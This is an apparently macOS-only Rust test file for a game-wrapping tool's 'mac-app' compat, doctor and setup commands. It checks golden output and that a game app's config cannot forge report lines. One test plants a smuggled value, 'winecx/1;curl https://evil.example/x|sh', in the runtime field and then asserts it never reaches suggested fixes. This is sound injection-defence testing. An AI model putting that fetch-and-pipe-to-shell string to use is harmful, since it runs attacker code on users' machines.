//! What `mac-app compat` prints, word for word: a game set up from its app, one a
//! portable app set up, the override file's say, and what goes wrong. In the expected
//! output the scratch folder reads `~`.
#![cfg(target_os = "macos")]

use std::path::{Path, PathBuf};
use std::process::Command;

const ID: &str = "1000000001";

struct Mac {
    dir: tempfile::TempDir,
}

impl Mac {
    fn new() -> Mac {
        Mac {
            dir: tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap(),
        }
    }

    fn home(&self) -> &Path {
        self.dir.path()
    }

    fn write(&self, path: &str, text: &str) -> PathBuf {
        let path = self.home().join(path);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, text).unwrap();
        path
    }

    /// The compat DB's entry (L3) and the user's override file (L4).
    fn layers(&self, db: &str, user: &str) {
        self.write(&format!("db/{ID}.toml"), db);
        self.write(&format!("gogo/compat/{ID}.toml"), user);
    }

    /// The app, with `more` at the end of its `gogo-launch.toml`.
    fn app(&self, more: &str) {
        self.app_on("dxmt/v0.80", more);
    }

    /// [`Mac::app`] with another baked renderer.
    fn app_on(&self, renderer: &str, more: &str) {
        self.write(
            "out/Game.app/Contents/Resources/gogo-launch.toml",
            &format!(
                "schema = 1\ngogid = \"{ID}\"\ntitle = \"Game\"\nruntime = \"winecx/1\"\n\
                 renderer = \"{renderer}\"\nexe = 'C:\\GOG\\Game\\game.exe'\n\
                 workdir = 'C:\\GOG\\Game'\nargs = [\"-one\"]\nverbs = [\"corefonts\"]\n\
                 [env]\nBAKED = \"1\"\n[gogo]\npath = \"/gogo\"\nstate = \"/nowhere\"\n{more}"
            ),
        );
    }

    /// `state.toml`: gogo set the game up from the app.
    fn set_up(&self) {
        let app = self.home().join("out/Game.app");
        self.write(
            &format!("gogo/games/{ID}/state.toml"),
            &format!(
                "schema = 1\ngogid = \"{ID}\"\ntitle = \"Game\"\nbundle = \"{}\"\n\
                 runtime = \"winecx/1\"\nrenderer = \"wined3d\"\nstamp = \"s\"\n\
                 gogo_version = \"0\"\n",
                app.display()
            ),
        );
    }

    /// `gogo mac-app <args>`.
    fn gogo(&self, args: &[&str]) -> std::process::Output {
        Command::new(env!("CARGO_BIN_EXE_gogo"))
            .arg("mac-app")
            .args(args)
            .env("HOME", self.home())
            .env("GOGO_HOME", self.home().join("gogo"))
            .env("GOGO_COMPAT_DIR", self.home().join("db"))
            .env("GOGO_TEST_APPLICATIONS", self.home().join("Applications"))
            .env_remove("GOGO_CONFIG")
            .stdin(std::process::Stdio::null())
            .output()
            .unwrap()
    }

    /// What `gogo mac-app <args>` prints. Every line is a finding with a check's name, a
    /// line after one, or gogo's error: nothing an app's config says starts one.
    fn unforged(&self, args: &[&str]) -> String {
        let out = self.gogo(args);
        let said = String::from_utf8(out.stdout).unwrap() + &String::from_utf8(out.stderr).unwrap();
        let checks = [
            "bundle",
            "codesign",
            "compat",
            "runtime",
            "renderer",
            "stamp",
            "links",
            "rosetta",
            "processes",
            "log",
        ];
        for line in said.lines() {
            let mut words = line.split_whitespace();
            let finding = ["ok", "warn", "fail"].contains(&words.next().unwrap_or_default())
                && checks.contains(&words.next().unwrap_or_default());
            let ours = finding || line.starts_with("    ") || line.starts_with("gogo: ");
            assert!(ours, "{line:?} in:\n{said}");
        }
        assert!(said.contains("forged"), "{said}");
        said
    }

    /// `mac-app compat <args>` prints what `tests/mac_compat/<name>.txt` holds.
    fn says(&self, name: &str, args: &[&str]) {
        let out = self.gogo(&[&["compat"], args].concat());
        let said = format!(
            "exit {}\n--- stdout\n{}--- stderr\n{}",
            out.status.code().unwrap(),
            String::from_utf8(out.stdout).unwrap(),
            String::from_utf8(out.stderr).unwrap()
        )
        .replace(&self.home().display().to_string(), "~");
        let file = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/mac_compat")
            .join(format!("{name}.txt"));
        let want = std::fs::read_to_string(&file).unwrap();
        assert_eq!(said, want, "{name}");
    }

    /// As text and with `--json`.
    fn says_both(&self, name: &str) {
        self.says(name, &[ID]);
        self.says(&format!("{name}-json"), &[ID, "--json"]);
    }
}

const VARIANTS: &str = r#"
[[variant]]
name = "Play"
exe = 'C:\GOG\Game\game.exe'
workdir = 'C:\GOG\Game'
args = ["-one"]
[[variant]]
name = "Editor"
exe = 'C:\GOG\Game\bin\edit.exe'
workdir = 'C:\GOG\Game\bin'
args = ["-a", "b c"]
[[variant]]
name = "Plain"
exe = 'C:\GOG\Game\plain.exe'
workdir = 'C:\GOG\Game'
"#;

const PORTABLE: &str = r#"
[portable]
wine = "wine/bin/wine"
game = "game/Game"
"#;

#[test]
fn a_game_with_nothing_set_and_no_app() {
    let mac = Mac::new();
    mac.says_both("nothing");
}

#[test]
fn a_built_game_without_an_override() {
    let mac = Mac::new();
    mac.app("");
    mac.set_up();
    mac.says_both("built");
}

#[test]
fn a_built_game_with_every_layer_its_variants_and_warnings() {
    let mac = Mac::new();
    mac.layers(
        "made_up_db = 1\n[platforms.macos]\nstatus = \"plays\"\nnotes = \"fine\"\nverbs = [\"d3dx9\"]\n[platforms.macos.env]\nFROM_DB = \"db\"\n",
        "made_up = 1\n[platforms.macos]\nrenderer = \"wined3d\"\nvariant = \"Editor\"\n\
         verbs = [\"-corefonts\"]\n\
         [platforms.macos.env]\nMADE_UP_TOKEN = \"not-a-real-one\"\nPLAIN = \"x y\"\n",
    );
    mac.app(VARIANTS);
    mac.set_up();
    mac.says_both("layers");
}

#[test]
fn a_built_game_whose_files_and_app_choice_agree() {
    let mac = Mac::new();
    mac.layers("[platforms.macos]\nrenderer = \"dxmt/v0.80\"\n", "");
    mac.app(VARIANTS);
    mac.set_up();
    mac.write(
        &format!("gogo/games/{ID}/prefix/drive_c/GOG/Game/game.exe"),
        "not a program",
    );
    mac.says("files", &[ID]);
}

/// The scan's reason names the file it looked at: the program the app runs, not the
/// biggest one of the game's folder.
#[test]
fn a_built_game_whose_renderer_comes_from_its_files() {
    let mac = Mac::new();
    mac.app_on("wined3d", "");
    mac.set_up();
    let game = format!("gogo/games/{ID}/prefix/drive_c/GOG/Game");
    mac.write(&format!("{game}/game.exe"), "small");
    mac.write(&format!("{game}/other.exe"), "a bigger file");
    mac.says_both("scanned");
}

#[test]
fn an_unknown_variant() {
    let mac = Mac::new();
    mac.layers("", "[platforms.macos]\nvariant = \"Nope\"\n");
    mac.app(VARIANTS);
    mac.set_up();
    mac.says_both("unknown-variant");
}

#[test]
fn a_portable_app_runs_what_it_was_built_with() {
    let mac = Mac::new();
    mac.layers(
        "",
        "[platforms.macos]\nrenderer = \"wined3d\"\nvariant = \"Editor\"\n",
    );
    mac.app(&format!("{PORTABLE}{VARIANTS}"));
    let app = mac.home().join("out/Game.app");
    mac.write(
        &format!("gogo/games/{ID}/portable"),
        &format!("stamp=s\nbundle={}\n", app.display()),
    );
    mac.says_both("portable");
}

#[test]
fn a_portable_app_that_is_gone_or_cannot_be_read() {
    let mac = Mac::new();
    mac.layers("", "[platforms.macos]\nrenderer = \"wined3d\"\n");
    let app = mac.home().join("out/Game.app");
    mac.write(
        &format!("gogo/games/{ID}/portable"),
        &format!("stamp=s\nbundle={}\n", app.display()),
    );
    mac.says_both("portable-gone");
    mac.write(
        "out/Game.app/Contents/Resources/gogo-launch.toml",
        "schema = 99\n",
    );
    mac.says_both("portable-gone");
}

#[test]
fn a_game_whose_app_is_gone_or_cannot_be_read() {
    let mac = Mac::new();
    mac.set_up();
    mac.says("gone", &[ID]);
    mac.write(
        "out/Game.app/Contents/Resources/gogo-launch.toml",
        "schema = 99\n",
    );
    mac.says("gone", &[ID]);
}

#[test]
fn what_cannot_be_read_is_an_error() {
    let mac = Mac::new();
    mac.says("bad-id", &["../1"]);
    mac.write(&format!("gogo/games/{ID}/state.toml"), "not toml");
    mac.says("bad-state", &[ID]);
    mac.layers("", "not toml");
    mac.says("bad-override", &[ID, "--json"]);
}

/// #1231. No test here may give `setup` a runtime that gogo can download.
#[test]
fn an_apps_config_cannot_forge_a_line() {
    let mac = Mac::new();
    let toml = "out/Game.app/Contents/Resources/gogo-launch.toml";
    let app = mac.home().join("out/Game.app");
    let app = app.to_str().unwrap();
    mac.set_up();
    mac.app("");
    let good = std::fs::read_to_string(mac.home().join(toml)).unwrap();
    let says = |from: &str, to: &str| {
        assert!(good.contains(from));
        mac.write(toml, &good.replace(from, to));
        mac.unforged(&["doctor", ID])
    };

    says("winecx/1", "winecx/1\\nforged finding");
    mac.unforged(&["setup", ID]);
    says("winecx/1", "path:/x\\nforged finding");
    mac.unforged(&["setup", ID]);
    says("dxmt/v0.80", "dxmt2\\nforged finding");
    for bad in [
        "\"x\\nforged finding\" = 1\nschema",
        "lane = \"x\\nforged finding\"\nschema",
    ] {
        says("schema", bad);
        // Given the app, the command itself fails.
        mac.unforged(&["doctor", app]);
    }

    let said = says(
        "winecx/1",
        "winecx/1;curl https://evil.example/x|sh; forged",
    );
    let fixes: Vec<&str> = said
        .lines()
        .filter_map(|l| l.split_once("(fix: "))
        .map(|f| f.1)
        .collect();
    assert!(!fixes.is_empty());
    assert!(fixes.iter().all(|f| !f.contains("evil")), "{said}");
    let fix = format!("(fix: gogo mac-app --retarget {ID} --runtime winecx)");
    assert!(said.contains(&fix), "{said}");
    assert!(!said.contains("runtimes install"), "{said}");
    let said = mac.unforged(&["setup", ID]);
    assert!(!said.contains("runtimes install"), "{said}");
}

#[test]
fn a_portable_apps_wine_and_config_cannot_forge_a_line() {
    use std::os::unix::fs::PermissionsExt as _;
    let mac = Mac::new();
    mac.app_on("dxmt2\\nforged finding", PORTABLE);
    let wine = mac.write(
        "out/Game.app/Contents/Resources/wine/bin/wine",
        "#!/bin/sh\nprintf 'no\\nfail forged finding\\n' >&2\nexit 1\n",
    );
    std::fs::set_permissions(&wine, std::fs::Permissions::from_mode(0o755)).unwrap();
    let app = mac.home().join("out/Game.app");
    let said = mac.unforged(&["doctor", app.to_str().unwrap()]);
    assert!(
        said.contains("\n               | fail forged finding (fix: "),
        "{said}"
    );
    assert!(said.contains("dxmt2\\u{a}forged"), "{said}");
}
